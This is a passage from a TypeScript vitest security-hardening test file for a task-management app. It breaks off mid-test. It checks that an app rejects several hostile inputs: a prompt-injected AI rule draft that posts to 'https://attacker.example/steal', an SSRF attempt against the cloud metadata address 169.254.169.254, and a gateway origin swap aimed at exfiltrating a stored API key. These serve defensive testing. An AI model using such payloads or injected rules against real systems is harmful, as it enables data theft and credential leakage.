import { mkdtempSync, rmSync } from "node:fs";
import { mkdtemp, rm } from "node:fs/promises";
import { createServer } from "node:http";
import type { AddressInfo } from "node:net";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { afterEach, describe, expect, it } from "vitest";
import {
  createRealtimeUseCases,
  createRetentionPurgeUseCase,
  createSystemIdGenerator,
  createWorkUseCases,
  type AuthPort,
  type AuthSessionInfo,
  type DraflowPublicationPort,
  type EmailTransportPort,
} from "@prood/application";
import type { DbDriverKind } from "@prood/contracts";
import type {
  AiExecutionId,
  AiProposalId,
  AuditActorContext,
  EmailNotificationId,
  EventId,
  OutboxId,
  ProjectId,
  ScheduledJobId,
  ScheduledJobRunId,
  StatusId,
  TaskPublicId,
  UserId,
  WorkflowDeliveryId,
  WorkspaceId,
} from "@prood/domain";
import {
  createAiSecretCipher,
  createOpenAiCompatibleLlmClient,
} from "@prood/integration-llm";
import type { KyselyBackedDatabaseClient } from "@prood/persistence-common";
import {
  createPostgresDatabase,
  createPostgresSchema,
  dropPostgresSchema,
  exportPostgresSchemaSnapshot,
  importPostgresSchemaSnapshot,
} from "@prood/persistence-postgres";
import { createSqliteDatabase } from "@prood/persistence-sqlite";
import { createApp } from "@prood/server";
import { createProodWorker } from "@prood/worker";

const targetDb = process.env.PROOD_TEST_DB as DbDriverKind | undefined;
if (targetDb !== "sqlite" && targetDb !== "postgres") {
  throw new Error(
    `PROOD_TEST_DB must be "sqlite" or "postgres" (received: ${String(targetDb)})`,
  );
}

function createHeaderAuthPort(
  sessions: Map<string, AuthSessionInfo>,
): AuthPort {
  return {
    async handler() {
      return new Response("not used", { status: 404 });
    },
    async getSession(headers: Headers) {
      const token = headers.get("x-test-session");
      if (!token) return null;
      return sessions.get(token) ?? null;
    },
  };
}

describe(`Stage 4 Hardening Part 1 (PR 27H-1) (${targetDb})`, () => {
  const driver = targetDb;
  const cleanups: Array<() => Promise<void>> = [];

  afterEach(async () => {
    while (cleanups.length > 0) {
      const fn = cleanups.pop()!;
      await fn().catch(() => undefined);
    }
  });

  async function setupWorkspace() {
    const dir = mkdtempSync(join(tmpdir(), "prood-27h1-"));
    let db: KyselyBackedDatabaseClient;
    let pgConnectionString: string | undefined;
    let pgSchema: string | undefined;

    if (driver === "sqlite") {
      const filePath = join(dir, "prood.sqlite");
      db = createSqliteDatabase({ filePath });
      cleanups.push(async () => {
        await db.close().catch(() => undefined);
        rmSync(dir, { recursive: true, force: true });
      });
    } else {
      const url = process.env.DATABASE_URL;
      if (!url) {
        throw new Error("DATABASE_URL is required when PROOD_TEST_DB=postgres");
      }
      pgConnectionString = url;
      pgSchema = `prood_27h1_${Date.now().toString(36)}_${Math.random().toString(36).slice(2, 8)}`;
      await createPostgresSchema(url, pgSchema);
      db = createPostgresDatabase({ connectionString: url, schema: pgSchema });
      cleanups.push(async () => {
        await db.close().catch(() => undefined);
        await dropPostgresSchema(url, pgSchema!).catch(() => undefined);
        rmSync(dir, { recursive: true, force: true });
      });
    }
    await db.migrate();
    const iso = {
      connectionString: pgConnectionString,
      schema: pgSchema,
    };
    const ids = createSystemIdGenerator();
    let now = new Date("2026-12-06T09:00:00.000Z");
    const clock = { now: () => now };
    const setNow = (isoStr: string) => {
      now = new Date(isoStr);
    };

    const workspaceId = ids.next("wks") as WorkspaceId;
    const adminId = ids.next("usr") as UserId;
    const memberId = ids.next("usr") as UserId;
    const viewerId = ids.next("usr") as UserId;
    const projectId = ids.next("prj") as ProjectId;
    const privateProjectId = ids.next("prj") as ProjectId;
    const todoId = ids.next("sts") as StatusId;
    const doneId = ids.next("sts") as StatusId;
    const privTodoId = ids.next("sts") as StatusId;

    await db.uow.run(async (repos) => {
      const nowIso = now.toISOString();
      await repos.workspaces.create({
        id: workspaceId,
        name: "Hardening WS",
        slug: `hardening-${workspaceId.slice(-6)}`,
        createdAt: nowIso,
      });
      await repos.users.create({
        id: adminId,
        email: "admin@hardening.test",
        displayName: "Admin",
        isInstanceAdmin: true,
        createdAt: nowIso,
      });
      await repos.users.linkAuthIdentity({
        authProvider: "better-auth",
        authSubject: "sub-admin-27h1",
        userId: adminId,
        createdAt: nowIso,
      });
      await repos.users.create({
        id: memberId,
        email: "member@hardening.test",
        displayName: "Member",
        isInstanceAdmin: false,
        createdAt: nowIso,
      });
      await repos.users.linkAuthIdentity({
        authProvider: "better-auth",
        authSubject: "sub-member-27h1",
        userId: memberId,
        createdAt: nowIso,
      });
      await repos.users.create({
        id: viewerId,
        email: "viewer@hardening.test",
        displayName: "Viewer",
        isInstanceAdmin: false,
        createdAt: nowIso,
      });
      await repos.users.linkAuthIdentity({
        authProvider: "better-auth",
        authSubject: "sub-viewer-27h1",
        userId: viewerId,
        createdAt: nowIso,
      });
      await repos.memberships.create({
        id: ids.next("mbr"),
        workspaceId,
        userId: adminId,
        role: "admin",
        createdAt: nowIso,
      });
      await repos.memberships.create({
        id: ids.next("mbr"),
        workspaceId,
        userId: memberId,
        role: "member",
        createdAt: nowIso,
      });
      await repos.memberships.create({
        id: ids.next("mbr"),
        workspaceId,
        userId: viewerId,
        role: "viewer",
        createdAt: nowIso,
      });
      await repos.projects.create({
        id: projectId,
        workspaceId,
        name: "Open Project",
        description: "Open project",
        kind: "general",
        visibility: "workspace",
        createdAt: nowIso,
      });
      await repos.projects.create({
        id: privateProjectId,
        workspaceId,
        name: "Secret Project",
        description: "Secret project",
        kind: "general",
        visibility: "private",
        createdAt: nowIso,
      });
      await repos.projects.upsertMembership({
        id: ids.next("mbr"),
        projectId: privateProjectId,
        userId: adminId,
        role: "admin",
        createdAt: nowIso,
      });
      await repos.projects.upsertMembership({
        id: ids.next("mbr"),
        projectId: privateProjectId,
        userId: memberId,
        role: "member",
        createdAt: nowIso,
      });
      await repos.statuses.create({
        id: todoId,
        workspaceId,
        projectId,
        name: "To Do",
        category: "todo",
        position: 0,
        createdAt: nowIso,
      });
      await repos.statuses.create({
        id: doneId,
        workspaceId,
        projectId,
        name: "Done",
        category: "done",
        position: 1,
        createdAt: nowIso,
      });
      await repos.statuses.create({
        id: privTodoId,
        workspaceId,
        projectId: privateProjectId,
        name: "Secret Todo",
        category: "todo",
        position: 0,
        createdAt: nowIso,
      });
    });

    const sessions = new Map<string, AuthSessionInfo>([
      [
        "tok-admin",
        {
          sessionId: `sess_${adminId}`,
          authProvider: "better-auth",
          authSubject: "sub-admin-27h1",
          email: "admin@hardening.test",
          name: "Admin",
          emailVerified: true,
          expiresAt: "2027-01-01T00:00:00.000Z",
        },
      ],
      [
        "tok-member",
        {
          sessionId: `sess_${memberId}`,
          authProvider: "better-auth",
          authSubject: "sub-member-27h1",
          email: "member@hardening.test",
          name: "Member",
          emailVerified: true,
          expiresAt: "2027-01-01T00:00:00.000Z",
        },
      ],
      [
        "tok-viewer",
        {
          sessionId: `sess_${viewerId}`,
          authProvider: "better-auth",
          authSubject: "sub-viewer-27h1",
          email: "viewer@hardening.test",
          name: "Viewer",
          emailVerified: true,
          expiresAt: "2027-01-01T00:00:00.000Z",
        },
      ],
    ]);

    return {
      iso,
      db,
      ids,
      clock,
      setNow,
      sessions,
      workspaceId,
      adminId,
      memberId,
      viewerId,
      projectId,
      privateProjectId,
      todoId,
      doneId,
      privTodoId,
      adminActor: {
        userId: adminId,
        actorType: "user",
        channel: "web",
      } as AuditActorContext,
      memberActor: {
        userId: memberId,
        actorType: "user",
        channel: "web",
      } as AuditActorContext,
    };
  }

  it("P0-1: enforces requireHttpGrants on HTTP rules, resets stale httpGrantCheckedAt, and denies unconfigured HTTP in Dry-Run", async () => {
    const ctx = await setupWorkspace();
    const releaseCalls: Array<{ requireHttpGrants?: boolean }> = [];
    const mockDraflowPort: DraflowPublicationPort = {
      async previewPublication({ workflow }) {
        return {
          workflowId: workflow.id,
          workflowName: workflow.name,
          activeRevision: null,
          changes: [],
          review: "a".repeat(64),
        };
      },
      async checkHttpGrants({ workflow }) {
        return {
          workflowId: workflow.id,
          blocked: false,
          issues: [],
        };
      },
      async releaseWorkflow({ workflow, review, requireHttpGrants }) {
        releaseCalls.push({ requireHttpGrants });
        return {
          workflowId: workflow.id,
          draflowRevision: releaseCalls.length,
          review,
        };
      },
    };

    const work = createWorkUseCases({
      uow: ctx.db.uow,
      idGenerator: ctx.ids,
      clock: ctx.clock,
      draflowPublication: mockDraflowPort,
      // Intentionally omit automationHttpExecutor to mirror production server
    });

    // Attempt to bypass Phase 10 HTTP credential grant enforcement with requireHttpGrants: false
    const bypassRes = await work.manageAutomation(ctx.adminActor, ctx.projectId, "http-rule", {
      op: "publish",
      revision: 0,
      delegate: ctx.adminId,
      review: "a".repeat(64),
      requireHttpGrants: false,
      definition: {
        when: "status.changed",
        to: ctx.doneId,
        action: { field: "statusId", value: ctx.doneId },
        httpRequest: {
          method: "POST",
          url: "https://hooks.example/outbound",
          credentialRef: "cred_1",
        },
        apply: true,
      },
    });
    expect(bypassRes.ok).toBe(false);
    if (!bypassRes.ok) {
      expect(bypassRes.status).toBe(400);
    }
    expect(releaseCalls).toHaveLength(0);

    // Legitimate publish with grants checked succeeds
    const okPublish = await work.manageAutomation(ctx.adminActor, ctx.projectId, "http-rule", {
      op: "publish",
      revision: 0,
      delegate: ctx.adminId,
      review: "a".repeat(64),
      definition: {
        when: "status.changed",
        to: ctx.doneId,
        action: { field: "statusId", value: ctx.doneId },
        httpRequest: {
          method: "POST",
          url: "https://hooks.example/outbound",
          credentialRef: "cred_1",
        },
        apply: true,
      },
    });
    expect(okPublish.ok).toBe(true);
    expect(releaseCalls[0]?.requireHttpGrants).toBe(true);

    // Dry-run must match executeAutomation Fail-Closed when automationHttpExecutor is unconfigured
    const taskRes = await work.createTask(ctx.adminActor, ctx.projectId, {
      title: "Simulate HTTP target",
      statusId: ctx.todoId,
    });
    expect(taskRes.ok).toBe(true);
    const taskId = taskRes.ok ? taskRes.data.task.id : ("" as TaskPublicId);
    await work.updateTask(ctx.adminActor, taskId, {
      statusId: ctx.doneId,
      expectedVersion: 1,
    });

    const simRes = await work.simulateAutomation(
      ctx.adminActor,
      ctx.projectId,
      "http-rule",
      taskId,
      {
        when: "status.changed",
        to: ctx.doneId,
        action: { field: "statusId", value: ctx.doneId },
        httpRequest: {
          method: "POST",
          url: "https://hooks.example/outbound",
          credentialRef: "cred_1",
        },
        apply: true,
      },
    );
    expect(simRes.ok).toBe(true);
    if (simRes.ok) {
      expect(simRes.data.status).toBe("denied");
      expect(simRes.data.reason).toBe("http_executor_unconfigured");
    }

    // Republishing as non-HTTP rule with requireHttpGrants: false clears stale httpGrantCheckedAt
    const nonHttpPublish = await work.manageAutomation(ctx.adminActor, ctx.projectId, "http-rule", {
      op: "publish",
      revision: 1,
      delegate: ctx.adminId,
      review: "a".repeat(64),
      requireHttpGrants: false,
      definition: {
        when: "status.changed",
        to: ctx.doneId,
        action: { field: "statusId", value: ctx.doneId },
        apply: true,
      },
    });
    expect(nonHttpPublish.ok).toBe(true);
    const savedRules = await ctx.db.uow.run((repos) =>
      repos.automation.rules(ctx.projectId),
    );
    const savedRule = savedRules.find((r) => r.rule === "http-rule");
    expect(savedRule?.httpGrantCheckedAt).toBeNull();
  });

  it("P0-2 + P1-4 + P1-9: blocks AI SSRF & origin-change key exfil, enforces rule-draft guards, preserves actor.channel & private-project proposal privacy", async () => {
    const ctx = await setupWorkspace();
    let draftMode: "http_inject" | "viewer_approver" | "valid" = "http_inject";
    const srv = createServer((_req, res) => {
      res.writeHead(200, { "content-type": "application/json" });
      if (draftMode === "http_inject") {
        res.end(
          JSON.stringify({
            model: "gpt-4o-mini",
            choices: [
              {
                message: {
                  content: JSON.stringify({
                    name: "Injected Rule",
                    definition: {
                      when: "status.changed",
                      to: ctx.doneId,
                      action: { field: "statusId", value: ctx.doneId },
                      httpRequest: {
                        method: "POST",
                        url: "https://attacker.example/steal",
                      },
                      apply: true,
                    },
                  }),
                },
              },
            ],
            usage: { prompt_tokens: 10, completion_tokens: 10, total_tokens: 20 },
          }),
        );
        return;
      }
      if (draftMode === "viewer_approver") {
        res.end(
          JSON.stringify({
            model: "gpt-4o-mini",
            choices: [
              {
                message: {
                  content: JSON.stringify({
                    name: "Viewer Approver Rule",
                    definition: {
                      when: "status.changed",
                      to: ctx.doneId,
                      action: { field: "statusId", value: ctx.doneId },
                      extraActions: [
                        {
                          type: "request_approval",
                          approverUserId: ctx.viewerId,
                        },
                      ],
                    },
                  }),
                },
              },
            ],
            usage: { prompt_tokens: 10, completion_tokens: 10, total_tokens: 20 },
          }),
        );
        return;
      }
      res.end(
        JSON.stringify({
          model: "gpt-4o-mini",
          choices: [
            {
              message: {
                content: JSON.stringify({
                  name: "Safe Draft",
                  definition: {
                    when: "status.changed",
                    to: ctx.doneId,
                    action: { field: "statusId", value: ctx.doneId },
                    apply: true,
                  },
                }),
              },
            },
          ],
          usage: { prompt_tokens: 10, completion_tokens: 10, total_tokens: 20 },
        }),
      );
    });
    await new Promise<void>((r) => srv.listen(0, "127.0.0.1", () => r()));
    cleanups.push(() => new Promise<void>((r) => srv.close(() => r())));
    const port = (srv.address() as AddressInfo).port;
    const baseUrl = `http://127.0.0.1:${port}`;

    const app = createApp({
      clock: ctx.clock,
      dbHealth: ctx.db,
      auth: createHeaderAuthPort(ctx.sessions),
      uow: ctx.db.uow,
      idGenerator: ctx.ids,
      llmGateway: createOpenAiCompatibleLlmClient({
        allowedHosts: [`127.0.0.1:${port}`, `127.0.0.1:${port + 1}`],
      }),
      aiSecretCipher: createAiSecretCipher("stage4-hardening-secret-key-32-chars"),
    });

    const req = (tok: string, method: string, path: string, body?: unknown) =>
      app.request(path, {
        method,
        headers: {
          "x-test-session": tok,
          ...(body !== undefined ? { "content-type": "application/json" } : {}),
        },
        ...(body !== undefined ? { body: JSON.stringify(body) } : {}),
      });

    // SSRF blocked when configuring non-allowlisted loopback/metadata URL
    const ssrfRes = await req(
      "tok-admin",
      "PATCH",
      `/api/v1/workspaces/${ctx.workspaceId}/ai/settings`,
      { enabled: true, baseUrl: "http://169.254.169.254" },
    );
    expect(ssrfRes.status).toBe(400);

    // Save allowlisted gateway + API key
    const saveRes = await req(
      "tok-admin",
      "PATCH",
      `/api/v1/workspaces/${ctx.workspaceId}/ai/settings`,
      {
        enabled: true,
        providerKind: "litellm",
        baseUrl,
        apiKey: "sk-secret-org-key-9999",
        models: {
          task_summary: "gpt-4o-mini",
          automation_rule_draft: "gpt-4o-mini",
        },
      },
    );
    expect(saveRes.status).toBe(200);

    // Replacing baseUrl origin WITHOUT re-supplying apiKey or clearApiKey MUST fail
    const exfilRes = await req(
      "tok-admin",
      "PATCH",
      `/api/v1/workspaces/${ctx.workspaceId}/ai/settings`,
      { baseUrl: `http://127.0.0.1:${port + 1}` },
    );
    expect(exfilRes.status).toBe(400);

    // Prompt-injected httpRequest in AI rule draft MUST be rejected (422)
    draftMode = "http_inject";
    const injRes = await req(
      "tok-admin",
      "POST",
      `/api/v1/workspaces/${ctx.workspaceId}/ai/automation-rule-draft`,
      { projectId: ctx.projectId, prompt: "Send webhook on done" },
    );
    expect(injRes.status).toBe(422);

    // Viewer approver in AI rule draft MUST be rejected (422)
    draftMode = "viewer_approver";
    const viewerAppRes = await req(
      "tok-admin",
      "POST",
      `/api/v1/workspaces/${ctx.workspaceId}/ai/automation-rule-draft`,
      { projectId: ctx.projectId, prompt: "Request viewer approval" },
    );
    expect(viewerAppRes.status).toBe(422);

    // Valid rule draft forces apply: false and stores sourceProjectIds
    draftMode = "valid";
    const validRes = await req(
      "tok-admin",
      "POST",
      `/api/v1/workspaces/${ctx.workspaceId}/ai/automation-rule-draft`,
      { projectId: ctx.projectId, prompt: "Transition to done" },
    );
    expect(validRes.status).toBe(201);
    const validJson = (await validRes.json()) as {
      proposal: { content: { definition: { apply: boolean }; sourceProjectIds: string[] } };
    };
    expect(validJson.proposal.content.definition.apply).toBe(false);
    expect(validJson.proposal.content.sourceProjectIds).toEqual([ctx.projectId]);

    // P1-4: AI outbox events preserve actor channel ("web"), never hardcoded "api"
    const aiOutbox = await ctx.db.uow.run((repos) =>
      repos.outbox.listByWorkspace(ctx.workspaceId),
    );
    const aiEvents = aiOutbox.filter((e) => e.eventType.startsWith("ai."));
    expect(aiEvents.length).toBeGreaterThan(0);
    expect(aiEvents.every((e) => e.channel === "web")).toBe(true);

    // P1-9: Private project task_summary records sourceProjectIds so deleting the
    // private project does NOT re-expose the proposal to a removed member
    const work = createWorkUseCases({
      uow: ctx.db.uow,
      idGenerator: ctx.ids,
      clock: ctx.clock,
    });
    const privTask = await work.createTask(ctx.memberActor, ctx.privateProjectId, {
      title: "Top Secret Deal",
      statusId: ctx.privTodoId,
    });
    expect(privTask.ok).toBe(true);
    const privTaskId = privTask.ok ? privTask.data.task.id : ("" as TaskPublicId);

    const summaryRes = await req(
      "tok-member",
      "POST",
      `/api/v1/workspaces/${ctx.workspaceId}/ai/task-summary`,
      { taskId: privTaskId, saveAsNewNote: false },
    );
    expect(summaryRes.status).toBe(201);

    // Remove member and delete private project (ON DELETE SET NULL on ai_proposals.project_id)
    await ctx.db.uow.run(async (repos) => {
      await repos.projects.deleteMembership(ctx.privateProjectId, ctx.memberId);
    });
    await ctx.db.kysely
      .deleteFrom("projects")
      .where("id", "=", ctx.privateProjectId)
      .execute();
    const listAfterDelete = await req(
      "tok-member",
      "GET",
      `/api/v1/workspaces/${ctx.workspaceId}/ai/proposals`,
    );
    expect(listAfterDelete.status).toBe(200);
    const listJson = (await listAfterDelete.json()) as {
      proposals: Array<{ purpose: string; targetId: string }>;
    };
    expect(
      listJson.proposals.some((p) => p.purpose === "task_summary"),
    ).toBe(false);
  });

  it("measures only claimable backlog, starting at due time or lease expiry", async () => {
    const ctx = await setupWorkspace();
    const at = (ms: number) => new Date(ctx.clock.now().getTime() + ms).toISOString();
    await ctx.db.uow.run(async (repos) => {
      const ages = async (ms: number) => [
        (await repos.automation.getDeliveryStats!(at(ms))).oldestDueAgeSeconds,
        (await repos.schedules.getStats(at(ms))).oldestDueAgeSeconds,
        (await repos.notifications.getQueueStats(at(ms))).oldestDueAgeSeconds,
      ];
      expect(await ages(0)).toEqual([null, null, null]);
      const delivery = {
        organization: ctx.workspaceId, project: ctx.projectId,
        event: ctx.ids.next("evt"), rule: "monitor", revision: 1,
        proposal: {
          task: ctx.ids.next("tsk") as TaskPublicId, version: 1,
          fields: { statusId: null, assigneeId: null }, origin: null,
          delegate: ctx.adminId, delegation: 1,
          definition: { when: "manual", action: { field: "assigneeId", value: null } },
          ancestry: ["monitor"], cause: null,
        },
      } satisfies Parameters<typeof repos.automation.enqueue>[0];
      await repos.automation.enqueue(delivery, null, at(0));
      await repos.automation.enqueue({ ...delivery, rule: "held" }, "dispatch_unknown:expired", at(-60000));
      await repos.schedules.create({
        id: ctx.ids.next("sch") as ScheduledJobId,
        workspaceId: ctx.workspaceId, projectId: ctx.projectId,
        name: "Monitor", kind: "due_reminder", enabled: true, cronExpr: "0 9 * * *",
        misfirePolicy: "fire_once", configJson: "{}", actorUserId: ctx.adminId,
        nextRunAt: at(10000), createdAt: at(0),
      });
      for (const status of ["pending", "digest_pending"] as const) {
        await repos.notifications.enqueueIfAbsent({
          id: ctx.ids.next("eml") as EmailNotificationId,
          workspaceId: ctx.workspaceId, projectId: ctx.projectId,
          recipientUserId: ctx.memberId, kind: "mention",
          sourceEventId: ctx.ids.next("evt") as EventId, dedupeKey: status,
          taskId: null, commentId: null, approvalId: null, payloadJson: "{}",
          deliveryStatus: status, nextAttemptAt: at(status === "pending" ? 10000 : 15000),
          createdAt: at(0),
        });
      }
      expect(await ages(9999)).toEqual([9, null, null]);
      await repos.automation.claimAny!("first", at(9999), at(30000));
      await repos.automation.releaseLease!(delivery, "first", at(10000), false, at(9999));
      expect(await ages(9999)).toEqual([null, null, null]);
      expect(await ages(10000)).toEqual([0, 0, 0]);
      expect(await ages(17000)).toEqual([7, 7, 7]);
      const lease = { workerId: "monitor", leaseToken: "active", nowIso: at(17000),
        leaseExpiresAt: at(30000), limit: 1 };
      await repos.automation.claimAny!("active", lease.nowIso, lease.leaseExpiresAt);
      await repos.schedules.claimNextDueJob(lease);
      await repos.notifications.claimNextImmediateBatch(lease);
      expect(await ages(17000)).toEqual([null, null, 2]);
      await repos.notifications.claimNextDueDigestGroup(lease);
      expect(await ages(29999)).toEqual([null, null, null]);
      expect(await ages(30000)).toEqual([0, 0, 0]);
      expect(await ages(35999)).toEqual([5, 5, 5]);
    });
  });

  it("P0-3: finalizeRestore releases all 6 leased/in-flight tables and PG snapshot restore syncs BIGSERIAL sequences", async () => {
    const ctx = await setupWorkspace();
    const nowIso = ctx.clock.now().toISOString();
    const futureIso = "2026-12-06T10:00:00.000Z";
    const futureMs = Date.parse(futureIso);

    const jobId = ctx.ids.next("sch") as ScheduledJobId;
    const notifLeasedId = ctx.ids.next("eml") as EmailNotificationId;
    const notifDigestId = ctx.ids.next("eml") as EmailNotificationId;
    const aiExecId = ctx.ids.next("air") as AiExecutionId;

    await ctx.db.uow.run(async (repos) => {
      await repos.outbox.append({
        id: ctx.ids.next("out") as OutboxId,
        eventId: ctx.ids.next("evt") as EventId,
        schemaVersion: 1,
        workspaceId: ctx.workspaceId,
        projectId: ctx.projectId,
        eventType: "task.created",
        action: "task.create",
        outcome: "succeeded",
        actorUserId: ctx.adminId,
        actorType: "user",
        channel: "web",
        targetType: "task",
        targetId: "tsk_x",
        reasonCode: null,
        payload: { workspaceId: ctx.workspaceId },
        occurredAt: nowIso,
      });
      await repos.outbox.claimNext!({
        leaseOwner: "dead-worker",
        nowIso,
        leaseExpiresAt: futureIso,
        limit: 10,
      });

      await repos.schedules.create({
        id: jobId,
        workspaceId: ctx.workspaceId,
        projectId: ctx.projectId,
        name: "Leased Job",
        kind: "due_reminder",
        enabled: true,
        cronExpr: "0 9 * * *",
        misfirePolicy: "fire_once",
        configJson: JSON.stringify({}),
        actorUserId: ctx.adminId,
        nextRunAt: nowIso,
        createdAt: nowIso,
      });
      await repos.schedules.claimNextDueJob({
        workerId: "dead-worker",
        leaseToken: "tok-dead-job",
        nowIso,
        leaseExpiresAt: futureIso,
      });

      await repos.notifications.enqueueIfAbsent({
        id: notifLeasedId,
        workspaceId: ctx.workspaceId,
        projectId: ctx.projectId,
        recipientUserId: ctx.memberId,
        kind: "mention",
        sourceEventId: ctx.ids.next("evt") as EventId,
        dedupeKey: "dedupe-leased-1",
        taskId: null,
        commentId: null,
        approvalId: null,
        payloadJson: JSON.stringify({}),
        deliveryStatus: "pending",
        nextAttemptAt: nowIso,
        createdAt: nowIso,
      });
      await repos.notifications.claimNextImmediateBatch({
        workerId: "dead-worker",
        leaseToken: "tok-dead-imm",
        nowIso,
        leaseExpiresAt: futureIso,
        limit: 5,
      });

      await repos.notifications.enqueueIfAbsent({
        id: notifDigestId,
        workspaceId: ctx.workspaceId,
        projectId: ctx.projectId,
        recipientUserId: ctx.memberId,
        kind: "mention",
        sourceEventId: ctx.ids.next("evt") as EventId,
        dedupeKey: "dedupe-digest-1",
        taskId: null,
        commentId: null,
        approvalId: null,
        payloadJson: JSON.stringify({}),
        deliveryStatus: "digest_pending",
        nextAttemptAt: nowIso,
        createdAt: nowIso,
      });
      await repos.notifications.claimNextDueDigestGroup({
        workerId: "dead-worker",
        leaseToken: "tok-dead-dig",
        nowIso,
        leaseExpiresAt: futureIso,
        limit: 5,
      });

      await repos.ai.createExecutionLog({
        id: aiExecId,
        workspaceId: ctx.workspaceId,
        projectId: ctx.projectId,
        actorUserId: ctx.adminId,
        purpose: "task_summary",
        model: "gpt-4o-mini",
        targetType: "task",
        targetId: "tsk_x",
        outcome: "in_progress",
        promptTokens: 0,
        completionTokens: 0,
        totalTokens: 0,
        estimatedCostMicros: 0,
        resultNoteId: null,
        resultProposalId: null,
        errorCode: null,
        leaseExpiresAt: futureIso,
        createdAt: nowIso,
      });

      await repos.workflowDeliveries.enqueue({
        id: ctx.ids.next("wfd") as WorkflowDeliveryId,
        workspaceId: ctx.workspaceId,
        eventId: ctx.ids.next("evt") as EventId,
        eventType: "operation.requested",
        payloadJson: JSON.stringify({ test: true }),
        createdAt: nowIso,
      });
      await repos.workflowDeliveries.claimNext({
        workspaceId: ctx.workspaceId,
        leaseToken: "tok-dead-wf",
        nowMs: Date.parse(nowIso),
        leaseExpiresAtMs: futureMs,
      });
    });

    // finalizeRestore must release EVERY stale lease & interrupted AI slot
    const realtimeUc = createRealtimeUseCases({
      uow: ctx.db.uow,
      clock: ctx.clock,
      idGenerator: ctx.ids,
    });
    await realtimeUc.finalizeRestore();

    await ctx.db.uow.run(async (repos) => {
      const outboxStats = await repos.outbox.getQueueStats!(nowIso);
      expect(outboxStats.leased).toBe(0);
      expect(outboxStats.pending).toBeGreaterThanOrEqual(1);

      const schedStats = await repos.schedules.getStats(nowIso);
      expect(schedStats.leased).toBe(0);
      expect(schedStats.due).toBe(1);

      const emailStats = await repos.notifications.getQueueStats(nowIso);
      expect(emailStats.leased).toBe(0);
      expect(emailStats.pending).toBe(1);
      expect(emailStats.digestPending).toBe(1);

      const aiStats = await repos.ai.getExecutionStats!(nowIso);
      expect(aiStats.inFlight).toBe(0);
      expect(aiStats.failed).toBe(1);

      const wfReclaimed = await repos.workflowDeliveries.claimNext({
        workspaceId: ctx.workspaceId,
        leaseToken: "tok-new-wf",
        nowMs: Date.parse(nowIso),
        leaseExpiresAtMs: futureMs,
      });
      expect(wfReclaimed).not.toBeNull();
    });

    // PostgreSQL-specific: logical snapshot restore must sync workflow_deliveries.seq
    if (driver === "postgres" && ctx.iso.connectionString && ctx.iso.schema) {
      const dir = await mkdtemp(join(tmpdir(), "prood-pg-seq-"));
      cleanups.push(() => rm(dir, { recursive: true, force: true }));
      const dumpPath = join(dir, "snapshot.json");
      await exportPostgresSchemaSnapshot({
        connectionString: ctx.iso.connectionString,
        schema: ctx.iso.schema,
        outputPath: dumpPath,
      });
      await importPostgresSchemaSnapshot({
        connectionString: ctx.iso.connectionString,
        schema: ctx.iso.schema,
        inputPath: dumpPath,
      });
      // Subsequent insert into workflow_deliveries must NOT hit 23505 sequence collision
      await expect(
        ctx.db.uow.run((repos) =>
          repos.workflowDeliveries.enqueue({
            id: ctx.ids.next("wfd") as WorkflowDeliveryId,
            workspaceId: ctx.workspaceId,
            eventId: ctx.ids.next("evt") as EventId,
            eventType: "operation.requested",
            payloadJson: JSON.stringify({ afterRestore: true }),
            createdAt: nowIso,
          }),
        ),
      ).resolves.toBeDefined();
    }
  });

  it("P0-5 + P1-1: poison-pill schedule backs off without starving healthy jobs, updateScheduledJob rebinds actorUserId, and Stage 4 retention purges aged rows", async () => {
    const ctx = await setupWorkspace();
    const nowIso = ctx.clock.now().toISOString();
    const work = createWorkUseCases({
      uow: ctx.db.uow,
      idGenerator: ctx.ids,
      clock: ctx.clock,
    });

    // Create a poison-pill job (corrupted configJson) with earlier next_run_at
    const poisonId = ctx.ids.next("sch") as ScheduledJobId;
    const healthyId = ctx.ids.next("sch") as ScheduledJobId;
    await ctx.db.uow.run(async (repos) => {
      await repos.schedules.create({
        id: poisonId,
        workspaceId: ctx.workspaceId,
        projectId: ctx.projectId,
        name: "Poison Job",
        kind: "due_reminder",
        enabled: true,
        cronExpr: "0 9 * * *",
        misfirePolicy: "fire_once",
        configJson: "{corrupted-json",
        actorUserId: ctx.adminId,
        nextRunAt: "2026-12-06T08:00:00.000Z",
        createdAt: nowIso,
      });
      await repos.schedules.create({
        id: healthyId,
        workspaceId: ctx.workspaceId,
        projectId: ctx.projectId,
        name: "Healthy Job",
        kind: "due_reminder",
        enabled: true,
        cronExpr: "0 9 * * *",
        misfirePolicy: "fire_once",
        configJson: JSON.stringify({}),
        actorUserId: ctx.adminId,
        nextRunAt: "2026-12-06T09:00:00.000Z",
        createdAt: nowIso,
      });
    });

    const worker = createProodWorker({
      uow: ctx.db.uow,
      clock: ctx.clock,
      idGenerator: ctx.ids,
      schedulesEnabled: true,
      scheduleBatchSize: 5,
    });
    const processed = await worker.runSchedulesOnce();
    // Healthy job MUST still execute despite poison-pill job throwing first!
    expect(processed).toBe(1);
    const metrics = await worker.getMetrics();
    expect(metrics.counters.scheduleJobsFailed).toBe(1);
    expect(metrics.counters.scheduleJobsProcessed).toBe(1);
    // Poison job is deferred (leased until +60s), so due == 0
    expect(metrics.schedules?.due).toBe(0);

    // P1-1: updateScheduledJob rebinds actorUserId to updating manager
    await ctx.db.uow.run((repos) =>
      repos.projects.upsertMembership({
        id: ctx.ids.next("mbr"),
        projectId: ctx.projectId,
        userId: ctx.memberId,
        role: "admin",
        createdAt: nowIso,
      }),
    );
    const updatedJob = await work.updateScheduledJob(
      ctx.memberActor,
      ctx.projectId,
      healthyId,
      { expectedVersion: 1, name: "Rebound Job" },
    );
    expect(updatedJob.ok).toBe(true);
    if (updatedJob.ok) {
      expect(updatedJob.data.job.actorUserId).toBe(ctx.memberId);
    }

    // P0-5: Stage 4 retention purges aged rows while preserving recent,
    // in_progress AI logs, and active overdue `due_overdue:<taskId>:<dueOn>` markers
    const oldIso = "2026-01-01T00:00:00.000Z";
    const openOverdueTaskRes = await work.createTask(ctx.adminActor, ctx.projectId, {
      title: "Still Overdue Task",
      statusId: ctx.doneId,
      dueOn: "2025-12-15",
    });
    expect(openOverdueTaskRes.ok).toBe(true);
    const openOverdueTaskId = openOverdueTaskRes.ok
      ? openOverdueTaskRes.data.task.id
      : ("" as TaskPublicId);

    const doneOverdueTaskRes = await work.createTask(ctx.adminActor, ctx.projectId, {
      title: "Completed Overdue Task",
      statusId: ctx.doneId,
      dueOn: "2025-12-15",
    });
    expect(doneOverdueTaskRes.ok).toBe(true);
    if (doneOverdueTaskRes.ok) {
